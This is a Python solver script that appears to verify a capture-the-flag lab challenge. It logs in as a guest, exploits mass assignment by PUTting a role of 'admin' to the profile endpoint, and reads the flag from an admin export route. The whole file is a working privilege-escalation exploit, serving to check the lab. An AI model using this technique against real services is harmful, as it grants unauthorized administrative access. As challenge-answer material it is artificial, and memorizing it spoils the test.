"""Exploit mass assignment on the profile endpoint to become admin."""

from __future__ import annotations

import json
import sys
import urllib.error
import urllib.request
from pathlib import Path

import yaml

CHALLENGE_DIR = Path(__file__).resolve().parents[1]
TARGET = yaml.safe_load((CHALLENGE_DIR / "challenge.yml").read_text(encoding="utf-8"))["lab"]["target"].rstrip("/")


def request_json(path: str, *, method: str = "GET", payload: dict | None = None, token: str | None = None) -> tuple[int, dict]:
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    request = urllib.request.Request(f"{TARGET}{path}", data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(request, timeout=8) as response:
            return response.status, json.loads(response.read().decode("utf-8"))
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")
        try:
            return exc.code, json.loads(body)
        except json.JSONDecodeError:
            return exc.code, {"raw": body}


def extract_flag() -> str:
    status, login = request_json(
        "/api/login", method="POST", payload={"username": "guest", "password": "guestpass"}
    )
    if status != 200 or "token" not in login:
        raise ValueError("Login API gagal.")
    token = login["token"]

    status, profile = request_json("/api/profile", token=token)
    if status != 200 or profile.get("role") != "member":
        raise ValueError("Profil awal tidak sesuai dugaan.")

    status, updated = request_json(
        "/api/profile", method="PUT", payload={"role": "admin"}, token=token
    )
    if status != 200 or updated.get("user", {}).get("role") != "admin":
        raise ValueError("Mass assignment role gagal.")

    status, export = request_json("/api/admin/export", token=token)
    flag = export.get("flag") if status == 200 else None
    if not isinstance(flag, str):
        raise ValueError("Flag tidak ditemukan pada laporan admin.")
    return flag


def main() -> int:
    try:
        print(extract_flag())
    except Exception as exc:  # noqa: BLE001
        print(f"Verifier gagal: {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
